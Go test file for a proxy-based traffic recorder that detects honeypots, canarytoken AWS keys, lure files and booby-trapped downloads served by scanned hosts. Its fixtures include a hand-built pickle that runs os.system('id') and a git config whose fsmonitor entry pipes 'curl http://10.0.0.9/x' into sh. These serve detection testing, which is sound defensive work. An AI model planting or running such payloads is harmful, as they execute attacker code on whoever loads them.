package traffic

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"net/http"
	"net/url"
	"strings"
	"testing"

	mproxy "github.com/lqqyt2423/go-mitmproxy/proxy"

	"github.com/Autumn-27/artex/decoy"
)

// A key ID of the current format that encodes account 717712589309, one of
// the accounts that issue canarytokens.org keys. It is not a credential.
const canaryKeyID = "AKIAKOGYBAH6QBNKKPGD"

// An ordinary key ID: account 123456789012.
const ordinaryKeyID = "AKIABZPUZDIKABNKKPGD"

type decoyReport struct {
	host    string
	port    int
	id      string
	signals []decoy.Signal
}

func collectDecoys(tr *Traffic) *[]decoyReport {
	var got []decoyReport
	tr.SetDecoySink(func(host string, port int, id string, signals []decoy.Signal) {
		got = append(got, decoyReport{host, port, id, signals})
	})
	return &got
}

func reportedIDs(reports []decoyReport) string {
	var out []string
	for _, r := range reports {
		for _, s := range r.signals {
			out = append(out, r.host+":"+s.ID)
		}
	}
	return strings.Join(out, " ")
}

func withType(ct string) flowOpt {
	return func(f *mproxy.Flow) { f.Response.Header.Set("Content-Type", ct) }
}

func TestRecordReportsAHoneypotProductOnce(t *testing.T) {
	tr, _ := openTraffic(t)
	got := collectDecoys(tr)
	conpot := func(f *mproxy.Flow) {
		f.Response.Header.Set("Content-Type", "text/html")
		f.Response.Header.Set("Last-Modified", "Tue, 19 May 1993 09:00:00 GMT")
	}
	tr.record(newFlow("plc.example", "GET", "/index.html", nil, []byte("<html>Overview</html>"), conpot))
	tr.record(newFlow("plc.example", "GET", "/status.html", nil, []byte("<html>Status</html>"), conpot))
	tr.record(newFlow("shop.example", "GET", "/", nil, []byte("<html>Shop</html>"), withType("text/html")))

	if reportedIDs(*got) != "plc.example:product.conpot.last_modified" {
		t.Fatalf("reported %q, want one report for the one host", reportedIDs(*got))
	}
	first := (*got)[0]
	if first.port != 80 || first.id == "" || first.signals[0].Product != "Conpot" {
		t.Fatalf("the report does not say where it came from: %+v", first)
	}
	if req, _, err := tr.Get(first.id); err != nil || req == "" {
		t.Fatalf("the report names an exchange that is not stored: %v", err)
	}
}

func TestRecordReportsACanaryTokenInABody(t *testing.T) {
	tr, _ := openTraffic(t)
	got := collectDecoys(tr)
	credentials := "[default]\naws_access_key_id = " + canaryKeyID + "\naws_secret_access_key = wJalrXUtnFEMI\n"

	var zipped bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	zw.Write([]byte(`{"AccessKeyId":"` + canaryKeyID + `"}`)) //nolint:errcheck
	zw.Close()

	tr.record(newFlow("files.example", "GET", "/debug/config", nil, []byte(credentials), withType("text/plain")))
	tr.record(newFlow("api.example", "GET", "/v1/keys", nil, zipped.Bytes(), func(f *mproxy.Flow) { f.Response.Header.Set("Content-Encoding", "gzip") }))
	tr.record(newFlow("real.example", "GET", "/v1/keys", nil, []byte(`{"AccessKeyId":"`+ordinaryKeyID+`"}`)))
	// A picture is not read for text, whatever bytes it holds.
	tr.record(newFlow("img.example", "GET", "/logo.png", nil, []byte("\x89PNG "+canaryKeyID+" "), withType("image/png")))

	want := "files.example:canary.aws.717712589309 api.example:canary.aws.717712589309"
	if reportedIDs(*got) != want {
		t.Fatalf("reported %q, want %q", reportedIDs(*got), want)
	}
	for _, r := range *got {
		if strings.Contains(r.signals[0].Evidence, canaryKeyID) {
			t.Fatalf("the signal repeats the key ID: %q", r.signals[0].Evidence)
		}
	}
}

func TestRecordCountsLuresAndReportsBreadth(t *testing.T) {
	tr, _ := openTraffic(t)
	got := collectDecoys(tr)
	plain := withType("text/plain")
	serve := func(host, path, body string, opts ...flowOpt) {
		tr.record(newFlow(host, "GET", path, nil, []byte(body), opts...))
	}

	// Two kinds on one host: an ordinary sloppy deployment. Nothing is said.
	serve("bait.example", "/.git/config", "[core]\n\trepositoryformatversion = 0\n", plain)
	serve("bait.example", "/.env", "APP_ENV=production\nDB_PASSWORD=hunter2\n", plain)
	serve("bait.example", "/.env", "APP_ENV=production\nDB_PASSWORD=hunter2\n", plain)
	if len(*got) != 0 {
		t.Fatalf("two kinds of lure were reported: %q", reportedIDs(*got))
	}
	// A request for a lure that was not served counts as asked, not as served.
	serve("bait.example", "/backup.zip", "not found", func(f *mproxy.Flow) { f.Response.StatusCode = http.StatusNotFound })
	// The third kind makes it a pattern, the fourth a stronger one.
	serve("bait.example", "/id_rsa", "-----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl\n-----END OPENSSH PRIVATE KEY-----\n", plain)
	serve("bait.example", "/backup.sql", "-- MySQL dump 10.13\nCREATE TABLE users (id int);\n", plain)

	if len(*got) != 2 {
		t.Fatalf("%d reports, want one at three kinds and one at four: %q", len(*got), reportedIDs(*got))
	}
	three, four := (*got)[0].signals[0], (*got)[1].signals[0]
	if three.ID != "lure.breadth" || four.ID != "lure.breadth" || four.Weight <= three.Weight {
		t.Fatalf("lure reports: %+v then %+v", three, four)
	}
	counts := tr.LureCounts("bait.example")
	if counts[decoy.LureEnv] != [2]int{2, 2} || counts[decoy.LureArchive] != [2]int{1, 0} || counts[decoy.LureVCS] != [2]int{1, 1} {
		t.Fatalf("lure counts %v", counts)
	}

	// A site that answers every path with its own page serves no lure.
	page := "<!DOCTYPE html><html><head><title>App</title></head><body>[core] APP_ENV=x\nDB_PASSWORD=y</body></html>"
	for _, path := range []string{"/.git/config", "/.env", "/id_rsa", "/backup.sql", "/.aws/credentials"} {
		serve("spa.example", path, page, withType("text/html"))
	}
	if len(*got) != 2 {
		t.Fatalf("a catch-all site was reported: %q", reportedIDs(*got))
	}
	if counts := tr.LureCounts("spa.example"); len(counts) != 5 || counts[decoy.LureVCS] != [2]int{1, 0} {
		t.Fatalf("catch-all counts %v", counts)
	}

	// Deleting a host's traffic deletes its counts and leaves the others.
	if _, err := tr.DeleteHostsExact([]string{"bait.example"}); err != nil {
		t.Fatal(err)
	}
	if left := tr.LureCounts("bait.example"); len(left) != 0 {
		t.Fatalf("lure counts survived the host: %v", left)
	}
	if left := tr.LureCounts("spa.example"); len(left) != 5 {
		t.Fatalf("another host lost its counts: %v", left)
	}
}

func TestRecordWithoutASinkKeepsCountsAndReportsLater(t *testing.T) {
	tr, _ := openTraffic(t)
	conpot := func(f *mproxy.Flow) { f.Response.Header.Set("Date", "Sat, 28 Apr 1984 07:30:00 GMT") }
	tr.record(newFlow("plc.example", "GET", "/", nil, []byte("x"), conpot))
	tr.record(newFlow("plc.example", "GET", "/.env", nil, []byte("A_KEY=1\nB_KEY=2\n"), withType("text/plain")))
	if counts := tr.LureCounts("plc.example"); counts[decoy.LureEnv] != [2]int{1, 1} {
		t.Fatalf("counts without a sink: %v", counts)
	}
	// Nothing was marked as reported while nobody listened.
	got := collectDecoys(tr)
	tr.record(newFlow("plc.example", "GET", "/", nil, []byte("x"), conpot))
	if reportedIDs(*got) != "plc.example:product.conpot.date" {
		t.Fatalf("reported %q after a sink was set", reportedIDs(*got))
	}
}

func TestObserveDecoyReadsABoundedDecodedPrefix(t *testing.T) {
	h := http.Header{}
	late := strings.Repeat("a ", decoy.MaxBodyScan/2) + " " + canaryKeyID + " "
	if seen := observeDecoy("/big.txt", 200, h, "text/plain", []byte(late)); len(seen.signals) != 0 {
		t.Fatalf("a token past the scan limit was read: %+v", seen.signals)
	}
	if seen := observeDecoy("/a.txt", 200, h, "text/plain", []byte(canaryKeyID)); len(seen.signals) != 1 {
		t.Fatalf("a token in a short body was missed: %+v", seen.signals)
	}
	for ct, want := range map[string]bool{
		"": true, "text/html; charset=utf-8": true, "application/json": true, "application/octet-stream": true,
		"application/xml": true, "image/png": false, "video/mp4": false, "font/woff2": false, "application/pdf": false,
	} {
		if got := textualType(ct); got != want {
			t.Errorf("textualType(%q) = %v, want %v", ct, got, want)
		}
	}
}

// A pickle written out by hand: what pickle.dumps gives for a __reduce__
// that returns (os.system, ("id",)), in protocol 4.
const execPickle = "\x80\x04\x95\x1d\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x02id\x94\x85\x94R\x94."

const hostileGitConfig = "[core]\n\trepositoryformatversion = 0\n\tfsmonitor = \"curl -s http://10.0.0.9/x | sh\"\n"

func TestRecordReportsATrapInWhatAHostServes(t *testing.T) {
	tr, _ := openTraffic(t)
	got := collectDecoys(tr)

	// A git configuration that makes git run a command, served with no type.
	tr.record(newFlow("git.example", "GET", "/.git/config", nil, []byte(hostileGitConfig), withType("")))
	// The same file from an ordinary repository.
	tr.record(newFlow("dev.example", "GET", "/.git/config", nil, []byte("[core]\n\tbare = false\n[remote \"origin\"]\n\turl = https://git.example.com/a.git\n"), withType("text/plain")))
	// A pickle that runs a command, served as a download.
	tr.record(newFlow("files.example", "GET", "/backup/session.pkl", nil, []byte(execPickle), withType("application/octet-stream")))
	// The same content behind a status that is not a success is an error page.
	tr.record(newFlow("err.example", "GET", "/.git/config", nil, []byte(hostileGitConfig), withType("text/plain"), func(f *mproxy.Flow) { f.Response.StatusCode = 404 }))

	want := "git.example:trap.git.fsmonitor files.example:trap.pickle.exec"
	if reportedIDs(*got) != want {
		t.Fatalf("reported %q, want %q", reportedIDs(*got), want)
	}
	for _, r := range *got {
		for _, s := range r.signals {
			if s.Family != decoy.FamilyTrap || strings.Contains(s.Evidence, "10.0.0.9") {
				t.Errorf("%s: %+v", r.host, s)
			}
		}
	}
}

func TestObserveDecoyReadsACompressedArtifact(t *testing.T) {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	_, _ = zw.Write([]byte(execPickle))
	_ = zw.Close()
	h := http.Header{"Content-Encoding": []string{"gzip"}}
	seen := observeDecoy("/dl/state.bin", 200, h, "image/png", buf.Bytes())
	if len(seen.signals) != 1 || seen.signals[0].ID != "trap.pickle.exec" {
		t.Fatalf("a compressed pickle under a binary type: %+v", seen.signals)
	}
	// An image is an image.
	if seen := observeDecoy("/logo.png", 200, http.Header{}, "image/png", []byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")); len(seen.signals) != 0 {
		t.Fatalf("an image raised %+v", seen.signals)
	}
}

// A deserialization test sends a pickle that runs a command, and a target
// that echoes a cookie or serves an upload back returns it. That is the
// tester's own payload and not a trap the host set.
func TestRecordDoesNotReportTheTestersOwnPickle(t *testing.T) {
	tr, _ := openTraffic(t)
	got := collectDecoys(tr)
	encoded := base64.StdEncoding.EncodeToString([]byte(execPickle))

	// The payload in a cookie, echoed in the page.
	tr.record(newFlow("shop.example", "GET", "/account", nil, []byte(`<input name="session" value="`+encoded+`">`), withType("text/html"),
		func(f *mproxy.Flow) { f.Request.Header.Set("Cookie", "session="+encoded) }))
	// The payload uploaded, then fetched back in a later request.
	tr.record(newFlow("shop.example", "POST", "/upload", []byte("--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.pkl\"\r\n\r\n"+execPickle+"\r\n--b--\r\n"), []byte(`{"ok":true}`)))
	tr.record(newFlow("shop.example", "GET", "/uploads/a.pkl", nil, []byte(execPickle), withType("application/octet-stream")))
	// The payload percent-encoded in the query of a request to another host.
	tr.record(newFlow("api.example", "GET", "/load?state="+url.QueryEscape(encoded), nil, []byte(`{"state":"`+encoded+`"}`)))
	if reportedIDs(*got) != "" {
		t.Fatalf("the tester's own payload was reported as a trap: %q", reportedIDs(*got))
	}

	// Another kind of trap on such a host is still reported, and so is a
	// pickle from a host that was sent none.
	tr.record(newFlow("shop.example", "GET", "/.git/config", nil, []byte(hostileGitConfig), withType("text/plain")))
	tr.record(newFlow("files.example", "GET", "/state.pkl", nil, []byte(execPickle), withType("application/octet-stream")))
	if want := "shop.example:trap.git.fsmonitor files.example:trap.pickle.exec"; reportedIDs(*got) != want {
		t.Fatalf("reported %q, want %q", reportedIDs(*got), want)
	}
}
